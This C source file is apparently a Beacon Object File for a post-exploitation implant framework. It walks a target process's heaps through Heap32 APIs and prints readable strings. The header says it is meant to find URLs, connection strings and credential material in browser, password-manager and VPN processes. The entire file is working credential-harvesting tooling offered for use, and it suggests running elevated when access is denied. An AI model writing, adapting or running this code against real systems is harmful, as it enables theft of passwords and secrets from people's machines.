/*
 * bof-heapwalk <pid> [minlen] [max]        (pid 0 = current process)
 *
 * Walk a target process's heaps with Heap32ListFirst/Heap32First and scan
 * every committed block for printable ASCII and UTF-16 strings.  This finds
 * URLs, connection strings and credential material that live in browser,
 * password-manager and VPN process heaps.
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"
#include "heaphelp.h"

typedef struct {
    HANDLE hp;
    int minlen;
    int max;
    int hits;
    int blocks;
} heap_ctx;

static int hit_cb(ULONG_PTR addr, const char *text, void *vctx)
{
    heap_ctx *c = (heap_ctx *)vctx;
    if (c->hits >= c->max) return 0;
    BeaconPrintf(CALLBACK_OUTPUT, "  0x%016llx  %s\n",
                 (unsigned long long)addr, text);
    c->hits++;
    return 1;
}

static int block_cb(ULONG_PTR addr, SIZE_T size, DWORD flags, void *vctx)
{
    heap_ctx *c = (heap_ctx *)vctx;
    unsigned char buf[65536];
    SIZE_T off = 0;

    (void)flags;
    c->blocks++;
    if (c->hits >= c->max) return 1;
    while (off < size && c->hits < c->max) {
        DWORD want = (DWORD)((size - off) > sizeof(buf) ? sizeof(buf) : (size - off));
        int got = bof_read_proc(c->hp, (unsigned long long)(addr + off), buf, want);
        if (got > 0) {
            bof_scan_ascii(buf, got, addr + off, c->minlen, hit_cb, c);
            if (c->hits < c->max)
                bof_scan_utf16(buf, got, addr + off, c->minlen, hit_cb, c);
        }
        if (got <= 0) break;
        off += (SIZE_T)got;
        if (got < (int)want) break;
    }
    return c->hits >= c->max;
}

void go(char *args, int alen)
{
    datap parser;
    int pid, minlen = 6, max = 300;
    heap_ctx ctx;
    int heaps;

    BeaconDataParse(&parser, args, alen);
    pid = BeaconDataInt(&parser);
    minlen = BeaconDataInt(&parser);
    max = BeaconDataInt(&parser);
    if (minlen < 3) minlen = 3;
    if (max <= 0) max = 300;
    if (pid <= 0) {
        /* 0 means "the process this BOF is running in". */
        pid = (int)KERNEL32$GetCurrentProcessId();
    }

    ctx.hp = KERNEL32$OpenProcess(PROCESS_QUERY_INFORMATION | PROCESS_VM_READ,
                                  FALSE, (DWORD)pid);
    if (!ctx.hp) {
        bof_error_win32("OpenProcess", KERNEL32$GetLastError(),
                        "heap reads need PROCESS_VM_READ; try an elevated context");
        bof_error_num("pid", (unsigned long long)pid);
        return;
    }
    ctx.minlen = minlen;
    ctx.max = max;
    ctx.hits = 0;
    ctx.blocks = 0;

    BeaconPrintf(CALLBACK_OUTPUT, "================ heap walk ================\n");
    BeaconPrintf(CALLBACK_OUTPUT,
                 "[*] PID %d, minimum string length %d, limit %d\n",
                 pid, minlen, max);

    heaps = bof_heap_blocks((DWORD)pid, block_cb, &ctx);
    KERNEL32$CloseHandle(ctx.hp);

    BeaconPrintf(CALLBACK_OUTPUT,
                 "\n[*] %d heap(s), %d block(s), %d string(s)%s\n",
                 heaps < 0 ? 0 : heaps, ctx.blocks, ctx.hits,
                 ctx.hits >= max ? " (limit reached)" : "");
    if (!ctx.hits)
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[*] no strings found; the process may be protected, "
                     "exiting, or using mostly binary data\n");
}
